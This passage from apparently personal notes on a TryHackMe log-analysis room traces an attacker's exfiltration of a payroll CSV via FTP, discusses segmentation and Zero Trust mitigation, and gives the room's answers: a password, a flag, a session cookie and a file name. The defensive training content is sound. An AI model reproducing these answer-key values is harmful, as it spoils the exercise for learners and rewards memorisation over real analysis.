The final result in our logs shows that the attacker **downloaded** a potentially **sensitive CSV file** after gaining access to the payroll server. It was saved to Bill's desktop, which, if investigated chronologically without the current filters, is immediately followed by the "**FTP**" (**File Transfer Protocol**) command, likely to **exfiltrate** and **transfer** the stolen document back over to the attacker's system.

![The log event highlighting the attacker downloading a file from the payroll server called bank-details.csv](https://cdn-images.tryhackme.com/user-uploads/6490641ea027b100564fe00a/room-content/3f175a051d40d040ad930a5483431d8c.png)

**Mitigation**

The above analysis concludes that by gaining control over Bill's workstation, the attacker could further enumerate using the workstation's access and network to identify an internal resource vulnerable to a brute-force attack. By proxying through Bill's workstation, the attacker could access the internal resource and exfiltrate sensitive documents to the attacker's system.

There are several defence concepts around mitigating an attacker's ability to move freely around the network, such as **network segmentation**, **strict access controls**, and [**Zero Trust (opens in new tab)](https://www.microsoft.com/en-ca/security/business/zero-trust) principles**. Traditional security models relied on the assumption that threats were external and that once inside the network, users and devices could be trusted. However, this approach has proven inadequate with increasing internal threats. "Zero Trust", on the other hand, continuously authenticates and authorizes users, devices, and applications **before granting access** to resources.

**Answer the questions below**

> What was the password that the attacker used to access Bill's user account on the internal payroll website?
> 

Password123!

> What flag was included within the HTTP requests during the attacker's successful logins?
> 

THM{1m_1N_Y0ur_P4YR0LL}

![image.png](L2%20-%2015%202%20Servidae/image%209.png)

> What was the session cookie value that the attacker included in the cURL request at 18:58:08.001?
> 

dt5qhq423goknmq269rg1tal1a

> What is the name of the sensitive file that the attacker downloaded?
> 

bank-details.csv 

![image.png](L2%20-%2015%202%20Servidae/image%2010.png)

### Task 11 - Conclusion

To summarize our analysis, we identified several **indicators of compromise** on Bill's workstation. We mapped several of these log events to common tactics and techniques conducted by threat actors. Through a comprehensive exploration of search and filter functions in Kibana, we successfully deciphered the actions performed by a malicious actor on the compromised system.

We gained practical insights into the attacker's tactics and techniques and enhanced our understanding of **real-world cyber security incident scenarios**. This exercise highlighted the significance of log analysis and its role in detecting and mitigating security incidents, reinforcing the importance of continuous monitoring and analysis of log data to fortify our defences against malicious actors.

After completing the log analysis and gaining valuable insights into the actions of the malicious actor, it is essential to highlight that the analysis phase is just **one component** of the broader incident response process. Typically, the remaining incident response process involves **additional crucial steps** that are beyond the scope of this room but equally as important:

- **Containment**: Isolating the affected system or network segment to prevent further damage.
- **Eradication**: Removing the malicious presence from the compromised system.
- **Recovery**: Restoring the system or network to its normal functioning state.
- **Post-Incident Activity**: Assessing the incident, identifying root causes, documenting lessons learned, and implementing security enhancements.